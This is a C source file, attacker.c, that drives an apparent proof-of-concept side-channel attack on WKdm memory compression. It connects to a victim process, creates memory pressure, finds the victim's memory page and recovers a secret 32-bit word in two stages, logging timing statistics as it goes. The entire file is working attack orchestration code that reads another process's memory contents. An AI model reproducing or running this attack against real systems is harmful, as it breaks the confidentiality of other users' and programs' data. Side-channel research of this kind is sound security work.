/* attacker.c - Main orchestration for cross-process WKdm attack. */

#include "attack.h"

int main(int argc, char** argv) {
  setvbuf(stdout, NULL, _IONBF, 0);
  setvbuf(stderr, NULL, _IONBF, 0);
  uint64_t attack_start = now_ns();
  int retries = ENV_INT("WKDM_ATTACK_RETRIES", ATTACK_DEFAULT_RETRIES);
  int decision_margin = ENV_INT("WKDM_ATTACK_MARGIN", ATTACK_CLASSIFY_MARGIN);
  int find_attempts = ENV_INT("WKDM_FIND_ATTEMPTS", ATTACK_FIND_ATTEMPTS);
  double find_timeout_s = ENV_DOUBLE("WKDM_FIND_TIMEOUT_S", ATTACK_FIND_TIMEOUT_S);
  int pressure_margin_mb = ENV_INT("WKDM_PRESSURE_MARGIN_MB", ATTACK_PRESSURE_MARGIN_MB);
  int pressure_window_pct = ENV_INT("WKDM_CHURN_WINDOW_PCT", ATTACK_CHURN_WINDOW_PCT);
  int pressure_workers = ENV_INT("WKDM_CHURN_WORKERS", ATTACK_CHURN_WORKERS);
  int cold_alloc_mb = ENV_INT("WKDM_COLD_ALLOC_MB", ATTACK_COLD_ALLOC_MB);

  if (argc != 2 && argc != 4) {
    LOG_ERROR("Usage: %s <victim_pid> [scan_lo_upper22 scan_hi_upper22]\n", argv[0]);
    return 1;
  }

  pid_t victim_pid = (pid_t)atoi(argv[1]);

  uint32_t scan_lower_bound_upper22 = 0;
  uint32_t scan_upper_bound_upper22 = (1u << 22) - 1;
  if (argc == 4) {
    scan_lower_bound_upper22 = (uint32_t)strtoul(argv[2], NULL, 0);
    scan_upper_bound_upper22 = (uint32_t)strtoul(argv[3], NULL, 0);
  }

  LOG_PHASE("Attacker start (16-slot group test)\n");
  LOG_INFO("Target PID: %d\n", victim_pid);
  LOG_INFO("Socket path: %s\n", DEFAULT_SOCKET_PATH);
  LOG_INFO("Retries per probe: %d\n", retries);
  LOG_INFO("Decision margin: %d\n", decision_margin);
  LOG_INFO("Page discovery: attempts=%d timeout=%.1fs\n", find_attempts, find_timeout_s);
  LOG_INFO("Stage 1 scan range: upper22=0x%06X..0x%06X\n", scan_lower_bound_upper22, scan_upper_bound_upper22);
  fprintf(stderr, "\n");

  pressure_t pressure;
  stage1_result_t stage1;
  stage2_result_t stage2;

  LOG_PHASE("Connecting to victim...\n");
  int sock_fd = attacker_connect(DEFAULT_SOCKET_PATH);
  if (sock_fd < 0) {
    LOG_ERROR("FATAL: cannot connect to %s\n", DEFAULT_SOCKET_PATH);
    return 1;
  }
  LOG_INFO("Connected.\n");

  LOG_PHASE("Setting up memory pressure...\n");
  pin_perf_core(ATTACK_ATTACKER_CORE_TAG);

  const int pressure_core_tag_base = ATTACK_CHURN_CORE_TAG_BASE;

  LOG_INFO("Pressure setup: margin=%dMB window=%d%% workers=%d cold=%dMB churn-core-tags=%d..%d\n",
               pressure_margin_mb, pressure_window_pct, pressure_workers, cold_alloc_mb, pressure_core_tag_base,
               pressure_core_tag_base + pressure_workers - 1);

  uint64_t pressure_start = now_ns();
  uint64_t phys = get_phys_mem();
  if (setup_pressure_compression(&pressure, phys, pressure_margin_mb, pressure_window_pct, pressure_workers,
                                 pressure_core_tag_base, cold_alloc_mb) < 0) {
    LOG_ERROR("FATAL: pressure setup failed\n");
    return 1;
  }
  double pressure_setup_s = (double)(now_ns() - pressure_start) / 1e9;

  LOG_PHASE("Locating victim page...\n");
  uint64_t discovery_start = now_ns();
  uint64_t victim_addr = find_victim_page(sock_fd, victim_pid, find_timeout_s, find_attempts);
  if (victim_addr == 0) {
    LOG_ERROR("FATAL: could not identify victim page\n");
    return 1;
  }
  double discovery_s = (double)(now_ns() - discovery_start) / 1e9;

  attack_ctx_t ctx = {
      .sock_fd = sock_fd,
      .victim_pid = victim_pid,
      .victim_addr = victim_addr,
  };

  LOG_PHASE("Running Stage 1 (upper 23 bits)...\n");
  if (run_stage1(&ctx, retries, decision_margin, scan_lower_bound_upper22, scan_upper_bound_upper22, &stage1) < 0) {
    LOG_ERROR("Stage 1 failed: no match after %d candidates\n", stage1.stats.candidates_tested);
    return 1;
  }
  double stage1_total_s = stage1.stats.calibration_s + stage1.stats.elapsed_s;
  LOG_INFO("Stage 1 complete: upper=0x%08X bit9=%d (%d candidates, %.1fs, %.1f candidates/sec)\n",
           stage1.recovered_upper, stage1.recovered_bit9, stage1.stats.candidates_tested,
           stage1_total_s, stage1.stats.candidates_tested / stage1.stats.elapsed_s);

  LOG_PHASE("Running Stage 2 (lower 9 bits)...\n");
  int stage2_rc = run_stage2(&ctx, retries, decision_margin, stage1.recovered_upper, stage1.recovered_bit9, &stage2);
  if (stage2_rc < 0 && wkdm_total_packets(&stage2.calibration.counts) == 0) {
    LOG_ERROR("No suitable filler configuration found\n");
    return 1;
  }
  double stage2_total_s = stage2.stats.calibration_s + stage2.stats.elapsed_s;

  LOG_RESULT("\n");
  if (stage2.found) {
    LOG_RESULT("Recovered: 0x%08X\n", stage2.recovered_word);
  } else {
    LOG_RESULT("Stage 2 exhausted: no match among %d candidates (upper=0x%08X bit9=%d)\n",
               stage2.stats.candidates_tested, stage1.recovered_upper, stage1.recovered_bit9);
  }
  LOG_RESULT("Stage 1 calibration: %.2fs\n", stage1.stats.calibration_s);
  LOG_RESULT("Stage 1 search: %d candidates in %.1fs (%.1f/sec)\n", stage1.stats.candidates_tested,
             stage1.stats.elapsed_s, stage1.stats.candidates_tested / stage1.stats.elapsed_s);
  LOG_RESULT("Stage 2 calibration: %.2fs\n", stage2.stats.calibration_s);
  LOG_RESULT("Stage 2 search: %d candidates in %.1fs (%.1f/sec)\n", stage2.stats.candidates_tested,
             stage2.stats.elapsed_s, stage2.stats.candidates_tested / stage2.stats.elapsed_s);
  LOG_RESULT("Pressure setup: %.2fs\n", pressure_setup_s);
  LOG_RESULT("Page discovery: %.2fs\n", discovery_s);
  LOG_RESULT("Measured stages total: %.2fs\n", stage1_total_s + stage2_total_s);
  LOG_RESULT("Wall time: %.2fs\n", (double)(now_ns() - attack_start) / 1e9);

  LOG_PHASE("Attacker finished.\n");
  return 0;
}
